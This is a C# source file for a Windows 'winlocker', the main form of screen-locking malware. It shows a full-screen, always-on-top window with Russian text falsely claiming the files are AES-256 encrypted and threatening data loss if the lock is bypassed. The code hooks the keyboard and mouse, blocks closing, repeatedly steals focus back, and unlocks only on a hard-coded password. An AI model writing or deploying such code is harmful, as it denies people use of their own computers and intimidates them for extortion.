using System.Diagnostics;

namespace Winlocker;

internal sealed class WinlockerForm : Form
{
    private readonly TextBox _input;
    private readonly Label _hint;
    private readonly KeyboardHook _kb;
    private readonly MouseHook _ms;
    private readonly System.Windows.Forms.Timer _focusTimer;
    private BypassWarningForm? _warning;
    private DateTime _lastWarn = DateTime.MinValue;

    public WinlockerForm()
    {
        FormBorderStyle = FormBorderStyle.None;
        WindowState = FormWindowState.Maximized;
        TopMost = true;
        ShowInTaskbar = false;
        BackColor = Color.FromArgb(0, 51, 160);
        KeyPreview = true;

        var outer = new TableLayoutPanel
        {
            Dock = DockStyle.Fill,
            ColumnCount = 1,
            RowCount = 3,
            BackColor = Color.FromArgb(0, 51, 160),
        };
        outer.RowStyles.Add(new RowStyle(SizeType.Percent, 30));
        outer.RowStyles.Add(new RowStyle(SizeType.Percent, 50));
        outer.RowStyles.Add(new RowStyle(SizeType.Percent, 20));

        var center = new Panel { Dock = DockStyle.Fill };
        var border = new Panel
        {
            BorderStyle = BorderStyle.FixedSingle,
            BackColor = Color.FromArgb(0, 51, 160),
            Size = new Size(900, 380),
        };
        border.Location = new Point(0, 0);

        var title = new Label
        {
            Text = "ВАША СИСТЕМА ЗАШИФРОВАНА",
            ForeColor = Color.White,
            Font = new Font("Consolas", 32f, FontStyle.Bold),
            TextAlign = ContentAlignment.MiddleCenter,
            Dock = DockStyle.Top,
            Height = 80,
        };

        var desc = new Label
        {
            Text = "Все ваши файлы зашифрованы алгоритмом AES-256.\r\n" +
                   "Для восстановления доступа введите ключ разблокировки.\r\n" +
                   "Попытка обхода приведёт к безвозвратной потере данных.",
            ForeColor = Color.White,
            Font = new Font("Consolas", 16f, FontStyle.Regular),
            TextAlign = ContentAlignment.MiddleCenter,
            Dock = DockStyle.Top,
            Height = 160,
        };

        _input = new TextBox
        {
            BorderStyle = BorderStyle.None,
            BackColor = Color.FromArgb(0, 51, 160),
            ForeColor = Color.White,
            Font = new Font("Consolas", 20f, FontStyle.Bold),
            TextAlign = HorizontalAlignment.Center,
            Dock = DockStyle.Top,
            Height = 50,
            PasswordChar = '\0',
        };
        _input.KeyDown += InputKeyDown;

        var inputWrap = new Panel { Dock = DockStyle.Top, Height = 70, Padding = new Padding(80, 10, 80, 10) };
        inputWrap.Controls.Add(_input);
        _input.Dock = DockStyle.Fill;

        border.Controls.Add(desc);
        border.Controls.Add(inputWrap);
        border.Controls.Add(title);

        center.Controls.Add(border);
        center.Resize += (_, _) =>
        {
            border.Left = (center.Width - border.Width) / 2;
            border.Top = (center.Height - border.Height) / 2;
        };
        border.Anchor = AnchorStyles.None;

        _hint = new Label
        {
            Text = $"{Environment.MachineName} / {Environment.UserName}",
            ForeColor = Color.Gray,
            Font = new Font("Consolas", 9f),
            TextAlign = ContentAlignment.MiddleCenter,
            Dock = DockStyle.Fill,
        };

        outer.Controls.Add(new Panel { Dock = DockStyle.Fill, BackColor = Color.FromArgb(0, 51, 160) }, 0, 0);
        outer.Controls.Add(center, 0, 1);
        outer.Controls.Add(_hint, 0, 2);
        Controls.Add(outer);

        Deactivate += (_, _) => Reactivate();
        FormClosing += (_, e) => { if (!Recovery.IsRecovering) e.Cancel = true; };

        _kb = new KeyboardHook();
        _kb.OnBlocked += key => { Logger.Bypass($"key {key}"); ShowWarning(); };
        _ms = new MouseHook();

        _focusTimer = new System.Windows.Forms.Timer { Interval = 500 };
        _focusTimer.Tick += (_, _) => { if (Form.ActiveForm != this) Reactivate(); };
        _focusTimer.Start();

        _input.Focus();
    }

    private void Reactivate()
    {
        if (Recovery.IsRecovering) return;
        try { Activate(); BringToFront(); TopMost = true; } catch { }
    }

    private void ShowWarning()
    {
        if ((DateTime.UtcNow - _lastWarn).TotalMilliseconds < 800) return;
        _lastWarn = DateTime.UtcNow;
        if (_warning != null && !_warning.IsDisposed) return;
        _warning = new BypassWarningForm();
        _warning.Show(this);
    }

    private void InputKeyDown(object? s, KeyEventArgs e)
    {
        if (e.Control || e.Alt) { e.Handled = true; e.SuppressKeyPress = true; return; }
        if (e.KeyCode == Keys.V && e.Control) { e.Handled = true; e.SuppressKeyPress = true; return; }
        if (e.KeyCode == Keys.Enter)
        {
            e.Handled = true;
            e.SuppressKeyPress = true;
            CheckPassword();
        }
    }

    private void CheckPassword()
    {
        var entered = _input.Text.Trim();
        if (entered == Config.UnlockPassword)
        {
            Recovery.IsRecovering = true;
            Recovery.RunAll();
            _focusTimer.Stop();
            _kb.Dispose();
            _ms.Dispose();
            Close();
            Application.Exit();
        }
        else
        {
            _input.Clear();
            var orig = BackColor;
            BackColor = Color.DarkRed;
            var t = new System.Windows.Forms.Timer { Interval = 500 };
            t.Tick += (_, _) => { BackColor = orig; t.Stop(); t.Dispose(); };
            t.Start();
            Logger.Bypass($"wrong password len={entered.Length}");
        }
    }
}
